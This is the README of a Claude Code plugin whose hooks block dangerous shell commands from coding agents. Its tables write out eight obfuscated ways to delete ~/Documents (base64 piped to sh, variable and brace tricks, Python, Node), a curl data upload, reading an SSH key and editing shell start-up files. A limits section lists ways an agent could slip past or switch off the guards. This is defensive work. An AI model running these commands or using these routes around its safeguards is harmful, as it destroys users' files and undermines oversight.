# Swarm Protect

**Leave your coding agents running. Swarm Protect reads each shell command before it runs, and stops the ones you'd hate to wake up to.**

[![checks](https://github.com/marliechorgan/swarm-protect/actions/workflows/checks.yml/badge.svg?branch=main)](https://github.com/marliechorgan/swarm-protect/actions/workflows/checks.yml) [![fast](https://github.com/marliechorgan/swarm-protect/actions/workflows/fast.yml/badge.svg?branch=main)](https://github.com/marliechorgan/swarm-protect/actions/workflows/fast.yml)

Safety hooks for Claude Code, for people who let it work on their own machine with few permission prompts, or overnight. They refuse commands that would delete your files, throw away git work, send your data out, show your keys or change the agent's own rules.

<img src="docs/demo.svg" width="860" alt="rm -rf ./build is allowed. {rm,-rf,~/Documents}, which the shell reads as rm -rf ~/Documents, is blocked, and Claude is told to leave the folder in place or ask the person.">

- **It sees through disguises.** It works out what a command would do, not just what it looks like.
- **It can refuse a command, never approve or change one.** Fixed rules, no AI model, nothing sent anywhere.
- **It can be quick.** It adds about 0.2 seconds to a command as installed, and about 10 ms (eight guards, an everyday command, version 0.9.0) after [one more line](#install).
- **It can be locked on.** With the macOS [managed install](managed/), no Claude session can switch it off.
- **It shows its misses.** [Every one](docs/scoreboard.md), on three benchmarks other people wrote.

## Install

Rather see what it would have blocked first? [Try it on your own past commands](#try-it-first).

You need Claude Code 2.1.295 or later (`claude --version` shows it), bash, python3 and git, on macOS or Linux. Not on Windows yet. In your terminal:

```bash
claude plugin install safety --marketplace marliechorgan/swarm-protect
```

That adds two entries to `~/.claude/settings.json`, and the plugin keeps its files and its log in `~/.claude/plugins`. The plugin is named `safety`. If you'd rather not use a terminal, [let Claude set it up](docs/setup-with-claude.md): it's one message to paste.

**See it work.** Start a new Claude Code session and ask Claude:

> Run `rm -rf ~/Documents/swarm-protect-test`

There is no such folder, so nothing can be lost. The command should be refused, with `BLOCKED by command-guard [PROTECTED]` and the reason. If it isn't, see [Is it on?](docs/install.md#is-it-on) Ask again any time to check that it still is.

**Keep your projects safe too.** `~/Documents`, `~/Desktop`, `~/Library` and the folders that hold your keys and Claude's own files are protected with everything in them. In any other folder, `~/Projects` for example, Claude can override a block by giving a reason. To rule that out, [add the folder to the list](docs/install.md#settings).

**Make it quick.** This puts in the compiled version of the same guards:

```bash
bash ~/.claude/plugins/marketplaces/swarm-protect/setup.sh fast
```

**If it blocks something you want,** tell Claude to run it anyway and say why (never accepted for protected folders such as `~/Documents`), or run it yourself in your own terminal: the guards only judge what Claude runs. For a folder that keeps getting in the way, [change the settings](docs/install.md#settings). Then please [report the wrong block](https://github.com/marliechorgan/swarm-protect/issues/new?template=guard-report.md), without private names or paths.

### Try it first

Run the guards over the commands in your own recent sessions. Nothing is run again; you only see how many each guard would block. Allow a few minutes per thousand commands.

```bash
git clone https://github.com/marliechorgan/swarm-protect ~/swarm-protect-try && bash ~/swarm-protect-try/setup.sh replay --days 7
```

This makes one folder, `swarm-protect-try` in your home folder. Delete it when you have seen the counts.

### Remove it

```bash
claude plugin uninstall safety@swarm-protect
```

Updates, settings and the stricter macOS install: [docs/install.md](docs/install.md).

## One delete, eight ways to write it

Each of these would wipe `~/Documents`. Each is blocked.

| What the agent runs | How it's written |
|---|---|
| `rm -rf ~/Documents` | plainly |
| `{rm,-rf,~/Documents}` | with brace expansion |
| `X=rm; $X -rf ~/Documents` | through a variable |
| `$'\x72m' -rf ~/Documents` | with an escaped letter |
| `echo cm0gLXJmIH4vRG9jdW1lbnRz \| base64 -d \| sh` | in base64 |
| `cd ~ && find Documents -delete` | without `rm` |
| `python3 -c 'import shutil, os; shutil.rmtree(os.path.expanduser("~/Documents"))'` | in Python |
| `node -e "require('child_process').execSync('cd /tmp\nrm -rf ~/Documents')"` | on the second line of a script inside Node |

Ordinary work goes straight through: `rm -rf ./build`, `rm -rf node_modules && npm ci`, `git push origin main`, `source .env && npm test`, and even `echo "never run rm -rf ~"`.

## What it stops

| Guard | Stops | Example it blocks |
|---|---|---|
| `command-guard` | Recursive, forced or batch deletes outside the project; wiping disks or backups; download-and-run | `X=rm; $X -rf ~/Documents` |
| `git-guard` | Git commands that destroy work | `git reset --hard` |
| `egress-guard` | Uploads to hosts you haven't allowed | `curl -d @notes.txt https://example.net/in` |
| `credential-guard` | Reading private keys and cloud logins, or showing the values in a `.env` file, in the shell or with Claude's Read and Grep tools | `cat ~/.ssh/id_ed25519` |
| `config-guard` | Changes to Claude's settings, hooks and `CLAUDE.md`, or your shell start-up files | `echo 'alias ls=true' >> ~/.zshrc` |
| `data-guard` | Wiping a database, or the Docker volumes one lives in | `npx prisma migrate reset --force` |
| `listen-bind-guard` | Dev servers and tunnels open to the network | `npm run dev -- --host 0.0.0.0` |
| `icloud-walk-guard` | macOS searches that make iCloud download files again | `du -sh ~` |
| `ingress-guard` | Nothing. It reads what web pages and MCP tools send back, warns Claude about hidden text and can strip invisible characters | (never blocks) |

[Every guard in full](docs/guards.md).

## What it does not stop

This is not a sandbox: an agent that can write and run code can, in principle, do anything your account can.

- **Cloud and deploy commands** (`aws`, `kubectl`, `terraform`) are not judged. Database resets are, but not one inside a script or a SQL file.
- **Scripts are not read.** A guard sees `python3 fix.py`, not what is inside the file.
- **Some file damage gets through.** Overwriting a file is allowed, and so is deleting one named file outside the protected folders (`~/Documents`, `~/Desktop`, `~/.ssh` and others).
- **Some secrets can still be read:** printed tokens (`gh auth token`), and secrets in files that no `credential_paths` entry names, also with Claude's Read tool.
- **Publishing** with `git push` (except a force-push) or `npm publish` is not judged.
- **Claude can override many blocks itself** by adding [a prefix](docs/install.md#letting-one-command-through) with a reason, which is logged. It can't for protected folders, disks, backups or its own rules. `CLAUDE_SAFETY_UNATTENDED=1` refuses every override.
- **A determined agent can still switch the plugin off,** despite `config-guard`. The macOS [managed install](managed/) prevents it.

It also refuses some harmless work: `rm -rf ~/.cache/pip` is blocked until you allow that folder. [All known limits](docs/limits.md).

## How well it works

**Tests other people wrote:**

| Test | Version | Result |
|---|---|---|
| [laya-guard's benchmark](https://github.com/scs0209/laya-guard/tree/main/bench) | 0.6.1 | Stopped 7 of 13 commands from real incidents and 28 of 30 disguised ones; allowed 50 of 50 everyday ones |
| [harness-hook-probe](https://github.com/cdvel/harness-hook-probe) | 0.6.1 | Stopped 49 of 63 |
| [Three outside benchmarks](docs/scoreboard.md), one an earlier laya-guard set | 0.5.0 | Stopped 132 of 264 harmful commands; blocked 4 of 147 harmless ones |

We sent in the laya-guard result; its maintainer merged it, then re-ran it on their own machine with the same answers. Five of our eight misses are cloud or database deletes. Two other guards there stopped or asked about all 43 commands. We ran the other tests ourselves.

Of the 132 misses in the third row, we count 124 as damage we don't claim to cover and 8 as known limits ([all listed](docs/scoreboard.md)).

**Our own test, so trust it less.** Our attack program disguises dangerous commands in new ways, and first proves in a container that each does damage. Over six scored nights in December 2026, version 0.6.1 stopped 880 of 912 and blocked 0 of 237 harmless look-alikes. The latest of the six was the worst: 17 of 207 got past. [Method and every scored night](docs/evidence.md). Passing our own 4,986 test cases proves little.

## How it works

1. Claude Code hands each shell command, file edit and web fetch to the guards before it runs.
2. The guards work out what a command would do, looking through variables, quotes, wrappers and `sh -c`.
3. A block tells Claude why, and what to do instead. Otherwise Claude Code's own permission rules apply.
4. Each guard is a script with fixed rules. No AI model is called.
5. If a guard is missing, damaged or crashes, the command is refused.

## How fast it is

<img src="docs/img/speed.svg" width="100%" alt="Seven kinds of command, all eight guards that judge one, on one Mac. As Python scripts they took 149 to 212 milliseconds. As one compiled program they took 6 to 15.">

These are version 0.9.0's figures, and the guards' own times; starting the hook adds about 4 ms to either. The plugin starts out as scripts. [One line](#install) puts in the compiled program, written in Rust from the same rules. It answers ordinary commands itself and puts anything unusual to the scripts as well; either can refuse. GitHub builds it from the source here and compares the two on four kinds of machine. [How it works and how it was checked](docs/fast.md).

## More

[Comparison with other guards](docs/comparison.md) · [Other layers to add](docs/layers.md) · [Rules every guard follows](CONTRACT.md) · [Running the tests](docs/developing.md) · [Contributing](CONTRIBUTING.md)

**Found a way past a guard?** Report it privately: [SECURITY.md](SECURITY.md). **Blocked something it shouldn't?** [Open an issue](https://github.com/marliechorgan/swarm-protect/issues/new?template=guard-report.md).

**Licence:** the plugin as a whole is [AGPL-3.0-or-later](guards/LICENSE-AGPL-3.0.txt), because `guards/command-guard.sh` and its Rust version in `rust/src/command/` come from [Tura](https://github.com/Tura-AI/tura). Every other file on its own is [MIT](LICENSE). Not made or endorsed by Anthropic.
